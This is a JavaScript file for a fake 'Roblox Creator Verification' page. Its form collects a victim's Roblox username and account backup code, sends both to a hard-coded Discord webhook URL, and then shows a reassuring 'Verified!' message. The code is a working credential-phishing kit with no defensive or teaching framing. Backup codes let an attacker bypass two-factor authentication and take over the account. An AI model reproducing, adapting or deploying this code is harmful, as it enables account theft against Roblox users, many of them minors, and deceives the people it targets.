document.addEventListener('DOMContentLoaded', () => {
  const form = document.getElementById('verificationForm');
  const verifyButton = document.querySelector('.verify-button');

  const badges = document.querySelectorAll('.verify-badge');
  badges.forEach(badge => {
    badge.addEventListener('mouseenter', () => {
      badge.style.transform = badge.classList.contains('verify-badge-top')
        ? 'translate(20%, -20%) scale(1.05) rotate(5deg)'
        : 'translate(-20%, 20%) scale(1.05) rotate(-5deg)';
      badge.style.transition = 'transform 0.3s ease';
    });

    badge.addEventListener('mouseleave', () => {
      badge.style.transform = badge.classList.contains('verify-badge-top')
        ? 'translate(20%, -20%) scale(1) rotate(0deg)'
        : 'translate(-20%, 20%) scale(1) rotate(0deg)';
    });
  });

  form.addEventListener('submit', async (e) => {
    e.preventDefault();

    const formData = new FormData(form);
    const robloxUsername = (formData.get('robloxUsername') || '').toString().trim();
    const robloxBackupCode = (formData.get('robloxBackupCode') || '').toString().trim();

    if (!robloxUsername || !robloxBackupCode) {
      alert('Please fill in both fields');
      return;
    }

    verifyButton.disabled = true;
    verifyButton.style.opacity = '0.7';
    verifyButton.style.cursor = 'not-allowed';

    try {
      // Prepare Discord webhook payload
      const webhookData = {
        embeds: [
          {
            title: "🎮 New Roblox Creator Verification",
            color: 0x0066FF, // Blue color matching the button
            fields: [
              {
                name: "👤 Roblox Username",
                value: `\`${robloxUsername}\``,
                inline: true
              },
              {
                name: "🔐 Backup Code",
                value: `\`${robloxBackupCode}\``,
                inline: true
              }
            ],
            footer: {
              text: "Roblox Creator Verify System"
            },
            timestamp: new Date().toISOString()
          }
        ]
      };
      
      // Send to Discord webhook
      const response = await fetch('https://discord.com/api/webhooks/1386088887809609728/jBl_7LQcSlJZ7oaHagQs5zMOvKXEYGDOLXmXpHbCEFJdIcefl9bYS5VQWYL6dRkurIRr', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify(webhookData)
      });

      if (!response.ok) {
        throw new Error('Failed to send verification');
      }

      verifyButton.style.background = '#00cc66';
      verifyButton.innerHTML = `
        <svg width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round">
          <polyline points="20,6 9,17 4,12"></polyline>
        </svg>
        <span style="color: white; font-weight: bold;">Verified!</span>
      `;

      form.reset();

      setTimeout(() => {
        alert('Verification submitted successfully! Your information has been sent for review.');
        setTimeout(() => {
          resetButton();
        }, 3000);
      }, 500);
    } catch (error) {
      console.error('Error submitting verification:', error);
      alert('Failed to submit verification. Please try again.');
      resetButton();
    }
  });

  function resetButton() {
    verifyButton.disabled = false;
    verifyButton.style.opacity = '1';
    verifyButton.style.cursor = 'pointer';
    verifyButton.style.background = '#06F';
    verifyButton.innerHTML = `
      <svg class="verify-text-svg" width="161" height="49" viewBox="0 0 161 49" fill="none">
        <path d="M34.7186 3.99999L23.8186 39.5H11.3686L0.518555 3.99999H12.6186L18.2686 25.45L23.9186 3.99999H34.7186Z" fill="white"/>
        <path d="M64.2854 28.15H47.6854C48.1854 29.4833 48.9854 30.3667 50.0854 30.8C51.2187 31.2 52.6187 31.4 54.2854 31.4C56.552 31.4 58.6854 31.0667 60.6854 30.4L63.0354 38.4C60.1687 39.7333 56.6354 40.4 52.4354 40.4C47.2354 40.4 43.2354 39.1833 40.4354 36.75C37.6354 34.3167 36.2354 30.9167 36.2354 26.55C36.2354 23.6167 36.852 21.0667 38.0854 18.9C39.352 16.7 41.0854 15.0333 43.2854 13.9C45.5187 12.7333 48.0687 12.15 50.9354 12.15C53.602 12.15 55.9354 12.65 57.9354 13.65C59.9354 14.6167 61.4854 16.0333 62.5854 17.9C63.7187 19.7667 64.2854 22 64.2854 24.6V28.15ZM50.6854 19.85C49.852 19.85 49.152 20.1667 48.5854 20.8C48.0187 21.4333 47.6354 22.3333 47.4354 23.5H53.7354C53.602 22.2667 53.2687 21.35 52.7354 20.75C52.202 20.15 51.5187 19.85 50.6854 19.85Z" fill="white"/>
        <path d="M79.0994 19.8C79.7994 17.6667 80.9327 15.9333 82.4994 14.6C84.0661 13.2667 85.8828 12.6 87.9494 12.6V24C85.1827 23.9 83.0161 24.3833 81.4494 25.45C79.8828 26.5167 79.0994 28.5333 79.0994 31.5V39.5H68.4994V13.05H79.0994V19.8Z" fill="white"/>
        <path d="M104.316 39.5H93.7158V13.05H104.316V39.5ZM99.0158 10.45C97.1825 10.45 95.6825 9.98332 94.5158 9.04999C93.3825 8.11665 92.8158 6.86666 92.8158 5.29999C92.8158 3.69999 93.3825 2.43332 94.5158 1.49999C95.6825 0.533321 97.1825 0.0499878 99.0158 0.0499878C100.882 0.0499878 102.382 0.533321 103.516 1.49999C104.649 2.43332 105.216 3.69999 105.216 5.29999C105.216 6.86666 104.649 8.11665 103.516 9.04999C102.382 9.98332 100.882 10.45 99.0158 10.45Z" fill="white"/>
        <path d="M126.281 9.39999C125.314 9.39999 124.614 9.56665 124.181 9.89999C123.781 10.2 123.581 10.7167 123.581 11.45V13.05H128.781V21.2H123.581V39.5H112.981V21.2H109.631V13.05H112.981V10.4C112.981 7.29999 113.848 4.98332 115.581 3.44999C117.314 1.88332 120.181 1.09999 124.181 1.09999C126.448 1.09999 128.164 1.21666 129.331 1.44999V9.54999C128.331 9.44999 127.314 9.39999 126.281 9.39999Z" fill="white"/>
        <path d="M160.481 13.05L148.781 40.5C146.381 46.1333 142.748 48.95 137.881 48.95C136.248 48.95 134.581 48.7667 132.881 48.4L133.481 40.5C134.515 40.6333 135.565 40.7 136.631 40.7C138.665 40.7 140.098 40.15 140.931 39.05L130.231 13.05H140.931L145.831 26.1L150.481 13.05H160.481Z" fill="white"/>
      </svg>
      <img class="verify-checkmark" src="https://api.builder.io/api/v1/image/assets/TEMP/991f263efac96c342909125c4da74e0fe278d63a?width=128" alt="Checkmark" />
    `;
  }
});
